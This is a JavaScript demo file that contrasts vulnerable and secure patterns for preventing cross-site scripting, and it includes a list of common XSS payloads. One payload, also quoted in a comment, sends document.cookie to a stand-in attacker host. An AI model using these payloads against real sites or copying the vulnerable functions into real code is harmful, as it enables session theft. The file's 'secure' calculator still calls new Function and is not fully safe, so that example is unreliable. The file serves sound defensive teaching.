/**
 * XSS (Cross-Site Scripting) Vulnerability Demo
 * =============================================
 * Demonstrating VULNERABLE vs SECURE patterns for XSS prevention.
 * 
 * ⚠️ WARNING: The vulnerable examples are for educational purposes only!
 * NEVER use these patterns in production code!
 */

// =============================================================================
// ❌ VULNERABLE Examples - DO NOT USE!
// =============================================================================

/**
 * ❌ VULNERABLE: Direct innerHTML injection
 * 
 * An attacker could input: <img src=x onerror="alert('XSS')">
 * Or: <script>document.location='http://evil.com?cookie='+document.cookie</script>
 */
function vulnerableRenderComment(comment) {
    // ❌ NEVER do this with user input!
    const div = document.createElement('div');
    div.innerHTML = comment;
    return div;
}

/**
 * ❌ VULNERABLE: Using eval() with user input
 * 
 * This is extremely dangerous - attacker has full JavaScript execution!
 */
function vulnerableCalculate(expression) {
    // ❌ NEVER use eval with user input!
    return eval(expression);
}

/**
 * ❌ VULNERABLE: Setting href with user input
 * 
 * An attacker could input: javascript:alert('XSS')
 */
function vulnerableSetLink(url) {
    // ❌ Don't directly use user input in href
    const link = document.createElement('a');
    link.href = url;
    link.textContent = 'Click here';
    return link;
}

/**
 * ❌ VULNERABLE: Template literal injection
 * 
 * Still vulnerable even though it looks "modern"
 */
function vulnerableTemplate(username) {
    // ❌ This is still vulnerable!
    const html = `<div class="user-greeting">Hello, ${username}!</div>`;
    document.body.innerHTML += html;
}

// =============================================================================
// ✅ SECURE Examples - Use These Patterns!
// =============================================================================

/**
 * ✅ SECURE: Escape HTML entities
 */
function escapeHtml(text) {
    const escapeMap = {
        '&': '&amp;',
        '<': '&lt;',
        '>': '&gt;',
        '"': '&quot;',
        "'": '&#x27;',
        '/': '&#x2F;',
        '`': '&#x60;'
    };
    return String(text).replace(/[&<>"'`/]/g, char => escapeMap[char]);
}

/**
 * ✅ SECURE: Use textContent instead of innerHTML
 */
function secureRenderComment(comment) {
    const div = document.createElement('div');
    // ✅ textContent automatically escapes HTML
    div.textContent = comment;
    return div;
}

/**
 * ✅ SECURE: Create elements safely using DOM APIs
 */
function secureRenderUserCard(user) {
    const card = document.createElement('div');
    card.className = 'user-card';

    const nameEl = document.createElement('h3');
    nameEl.textContent = user.name;  // ✅ Safe

    const emailEl = document.createElement('p');
    emailEl.textContent = user.email;  // ✅ Safe

    card.appendChild(nameEl);
    card.appendChild(emailEl);

    return card;
}

/**
 * ✅ SECURE: Validate URLs before using
 */
function secureSetLink(url) {
    const link = document.createElement('a');

    // ✅ Validate the URL protocol
    try {
        const parsed = new URL(url);
        const allowedProtocols = ['http:', 'https:', 'mailto:'];

        if (!allowedProtocols.includes(parsed.protocol)) {
            console.warn('Invalid URL protocol rejected:', parsed.protocol);
            link.href = '#';
            link.textContent = 'Invalid link';
            return link;
        }

        link.href = parsed.href;
    } catch (e) {
        link.href = '#';
        link.textContent = 'Invalid link';
        return link;
    }

    link.textContent = 'Click here';
    // ✅ Add rel="noopener" for external links
    link.rel = 'noopener noreferrer';
    return link;
}

/**
 * ✅ SECURE: Safe calculation without eval
 */
function secureCalculate(expression) {
    // ✅ Only allow safe mathematical operations
    const sanitized = expression.replace(/[^0-9+\-*/().]/g, '');

    // Use a safe parser or math library instead of eval
    // For production, consider using libraries like math.js
    try {
        // Using Function constructor is slightly safer but still risky
        // Best practice: use a proper expression parser
        return new Function(`return ${sanitized}`)();
    } catch (e) {
        return NaN;
    }
}

/**
 * ✅ SECURE: Template with escaped output
 */
function secureTemplate(username) {
    const container = document.createElement('div');
    container.className = 'user-greeting';
    container.textContent = `Hello, ${username}!`;  // ✅ Safe
    return container;
}

// =============================================================================
// Content Security Policy (CSP) Examples
// =============================================================================

/**
 * CSP Header Examples (set on server)
 * 
 * Basic CSP:
 * Content-Security-Policy: default-src 'self';
 * 
 * More restrictive:
 * Content-Security-Policy: 
 *   default-src 'self';
 *   script-src 'self';
 *   style-src 'self' 'unsafe-inline';
 *   img-src 'self' data: https:;
 *   font-src 'self';
 *   connect-src 'self' https://api.example.com;
 *   frame-ancestors 'none';
 *   form-action 'self';
 *   
 * Report violations:
 * Content-Security-Policy-Report-Only: default-src 'self'; report-uri /csp-report
 */

/**
 * ✅ SECURE: Set CSP meta tag programmatically
 */
function setCSPMetaTag() {
    const meta = document.createElement('meta');
    meta.httpEquiv = 'Content-Security-Policy';
    meta.content = "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline';";
    document.head.appendChild(meta);
}

// =============================================================================
// DOMPurify Integration Example
// =============================================================================

/**
 * ✅ SECURE: Using DOMPurify for sanitization
 * 
 * First, install: npm install dompurify
 * 
 * This is the recommended approach for allowing some HTML while preventing XSS.
 */
function sanitizeWithDOMPurify(dirtyHtml) {
    // In a real app:
    // import DOMPurify from 'dompurify';
    // return DOMPurify.sanitize(dirtyHtml);

    // Placeholder for demo
    console.log('In production, use: DOMPurify.sanitize(dirtyHtml)');
    console.log('Install: npm install dompurify');
    return escapeHtml(dirtyHtml);  // Fallback to basic escaping
}

// =============================================================================
// Attack Demonstrations
// =============================================================================

const xssPayloads = [
    // Basic script injection
    '<script>alert("XSS")</script>',

    // Image onerror
    '<img src=x onerror="alert(\'XSS\')">',

    // SVG onload
    '<svg onload="alert(\'XSS\')">',

    // Event handler
    '<div onmouseover="alert(\'XSS\')">Hover me</div>',

    // javascript: URL
    'javascript:alert("XSS")',

    // Data URL
    '<a href="data:text/html,<script>alert(\'XSS\')</script>">Click</a>',

    // Encoded payload
    '<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(\'XSS\')">',

    // Cookie theft
    '<script>document.location="http://evil.com?c="+document.cookie</script>'
];

function demonstrateXSS() {
    console.log('='.repeat(70));
    console.log('XSS Attack Prevention Demo');
    console.log('='.repeat(70));

    console.log('\n🚨 Common XSS Payloads:');
    xssPayloads.forEach((payload, i) => {
        console.log(`  ${i + 1}. ${payload.substring(0, 60)}...`);
    });

    console.log('\n🛡️ How escapeHtml neutralizes attacks:');
    xssPayloads.slice(0, 3).forEach(payload => {
        console.log(`  Original: ${payload}`);
        console.log(`  Escaped:  ${escapeHtml(payload)}`);
        console.log('');
    });

    console.log('\n✅ Key Takeaways:');
    console.log('  1. Use textContent instead of innerHTML');
    console.log('  2. Escape HTML when you must use innerHTML');
    console.log('  3. Use DOMPurify for allowing safe HTML subsets');
    console.log('  4. Implement Content Security Policy (CSP)');
    console.log('  5. Validate URLs before using in href/src');
    console.log('  6. Never use eval() with user input');
    console.log('='.repeat(70));
}

// Run demo if executed directly
if (typeof require !== 'undefined' && require.main === module) {
    demonstrateXSS();
}

// Export for use as module
if (typeof module !== 'undefined' && module.exports) {
    module.exports = {
        escapeHtml,
        secureRenderComment,
        secureRenderUserCard,
        secureSetLink,
        secureCalculate,
        secureTemplate,
        sanitizeWithDOMPurify,
        demonstrateXSS
    };
}
